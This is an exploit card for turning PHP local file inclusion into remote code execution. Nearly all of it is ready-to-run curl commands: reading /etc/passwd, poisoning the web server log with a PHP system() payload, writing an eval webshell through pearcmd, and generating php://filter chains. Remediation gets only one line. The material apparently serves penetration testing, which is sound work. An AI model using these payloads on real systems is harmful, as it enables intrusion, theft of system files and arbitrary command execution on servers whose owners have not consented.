---
title: Local File Inclusion → RCE (log poisoning / pearcmd / PHP filter chain)
cve: none (implementation flaw)
severity: critical
cvss: 9.0
product: PHP application (include/require with user input)
versions: any
ports: 80, 443
keywords: lfi, file inclusion, log poisoning, pearcmd, filter chain, rce
entry: ?page=  ?file=  ?lang=  and other inclusion parameters
verified: false
sources: compiled from public sources (implementation flaw class)
---

## Fingerprint

```
GET /index.php?page=about        → renders normally
GET /index.php?page=../../../../etc/passwd → echoes root:x:0:0
```

## Preconditions

- An inclusion parameter exists and the path is not filtered; PHP environment.

## PoC

```bash
# 1) Confirm LFI
curl -s 'https://target/index.php?page=../../../../etc/passwd' | head -3

# 2) Log poisoning (most generic): first write PHP into access.log
curl -s 'https://target/' -A '<?php system($_GET[1]); ?>' -o /dev/null
curl -s 'https://target/index.php?page=/var/log/nginx/access.log&1=id' | grep -o 'uid=[^ <]*'
# Verdict: uid= appearing = RCE

# 3) Write a webshell via pearcmd (common on images with pear)
curl -s 'https://target/index.php?page=/usr/local/lib/php/pearcmd.php&+config-create+/<?=eval($_GET[1]);?>+/tmp/s.php'
curl -s 'https://target/index.php?page=/tmp/s.php&1=phpinfo();'

# 4) RCE without file inclusion: php://filter chain (generates arbitrary content)
python3 -m pip install php-filter-chain 2>/dev/null || true
#   php_filter_chain_generator.py --chain '<?php system("id");?>' > chain.txt
```

## Exploitation steps

1. First read `/etc/passwd` to confirm;
2. Log poisoning is the most reliable (write the UA first, then include);
3. Write a temporary webshell via pearcmd, or execute directly via filter chain;
4. Evidence: echoed uid= / file contents.

## Remediation and mitigation

- Whitelist-map the inclusion parameters; `open_basedir`; disable allow_url_include.

## References

- OWASP LFI/RFI; PHP filter chain research.
